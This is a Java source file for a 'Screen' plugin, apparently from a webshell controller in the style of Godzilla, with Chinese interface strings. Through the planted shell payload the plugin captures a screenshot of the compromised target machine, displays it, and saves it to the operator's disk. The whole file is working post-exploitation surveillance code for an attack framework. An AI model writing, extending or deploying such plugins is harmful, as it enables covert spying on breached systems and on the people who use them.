package shells.plugins.java;

import core.ApplicationContext;
import core.Encoding;
import core.annotation.PluginAnnotation;
import core.imp.Payload;
import core.imp.Plugin;
import core.shell.ShellEntity;
import core.ui.component.dialog.GFileChooser;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.GraphicsEnvironment;
import java.awt.event.ActionEvent;
import java.awt.event.ComponentAdapter;
import java.awt.event.ComponentEvent;
import java.awt.image.BufferedImage;
import java.io.ByteArrayInputStream;
import java.io.File;
import java.io.FileOutputStream;
import javax.imageio.ImageIO;
import javax.swing.ImageIcon;
import javax.swing.JButton;
import javax.swing.JLabel;
import javax.swing.JPanel;
import javax.swing.JScrollPane;
import javax.swing.JSplitPane;
import util.Log;
import util.automaticBindClick;
import util.http.ReqParameter;

@PluginAnnotation(
        payloadName = "JavaDynamicPayload",
        Name = "Screen",
        DisplayName = "屏幕截图"
)
public class Screen implements Plugin {
    private final JPanel panel = new JPanel(new BorderLayout());
    private final JButton runButton = new JButton("screen");
    private final JSplitPane splitPane = new JSplitPane();
    private final JLabel label;
    private ShellEntity shellEntity;
    private Payload payload;
    private Encoding encoding;

    public Screen() {
        this.splitPane.setOrientation(JSplitPane.VERTICAL_SPLIT);
        this.splitPane.setDividerSize(0);
        JPanel topPanel = new JPanel();
        topPanel.add(this.runButton);
        this.label = new JLabel(new ImageIcon());
        this.splitPane.setTopComponent(topPanel);
        this.splitPane.setBottomComponent(new JScrollPane(this.label));
        this.splitPane.addComponentListener(new ComponentAdapter() {
            @Override
            public void componentResized(ComponentEvent e) {
                Screen.this.splitPane.setDividerLocation(0.15d);
            }
        });
        this.panel.add(this.splitPane);
    }

    private void runButtonClick(ActionEvent actionEvent) {
        if (this.payload == null) {
            return;
        }
        byte[] data = this.payload.evalFunc(null, "screen", new ReqParameter());
        boolean interactive = !ApplicationContext.isHeadlessMode()
                && !GraphicsEnvironment.isHeadless()
                && !GOptionPane.SUPPRESS_UI;
        try {
            if (data == null || data.length == 0) {
                Log.error("screen capture returned empty bytes");
                if (interactive) {
                    GOptionPane.showMessageDialog(this.panel, "目标端未返回截图数据", "提示", GOptionPane.WARNING_MESSAGE);
                }
                return;
            }
            BufferedImage image = ImageIO.read(new ByteArrayInputStream(data));
            if (image == null) {
                Encoding enc = this.encoding != null ? this.encoding : Encoding.getEncoding(this.shellEntity);
                String msg = enc != null ? enc.Decoding(data) : new String(data);
                Log.error(msg);
                if (interactive) {
                    GOptionPane.showMessageDialog(this.panel, "截图失败: " + msg, "提示", GOptionPane.ERROR_MESSAGE);
                }
                return;
            }
            // Populate label icon first so headless callers never get blocked or aborted by a save dialog.
            this.label.setIcon(new ImageIcon(image));
            if (interactive) {
                GFileChooser chooser = new GFileChooser();
                File selectedFile = chooser.showSaveDialog(this.runButton);
                if (selectedFile != null) {
                    try (FileOutputStream fileOutputStream = new FileOutputStream(selectedFile)) {
                        fileOutputStream.write(data);
                    }
                    GOptionPane.showMessageDialog(
                            this.panel,
                            String.format("save screen to -> %s", selectedFile.getAbsolutePath()),
                            "提示",
                            GOptionPane.INFORMATION_MESSAGE
                    );
                }
            }
        } catch (Exception e) {
            Log.error(e);
        }
    }

    @Override
    public void init(ShellEntity shellEntity) {
        this.shellEntity = shellEntity;
        this.payload = shellEntity.getPayloadModule();
        this.encoding = Encoding.getEncoding(shellEntity);
        automaticBindClick.bindJButtonClick(this, this);
    }

    @Override
    public JPanel getView() {
        return this.panel;
    }
}
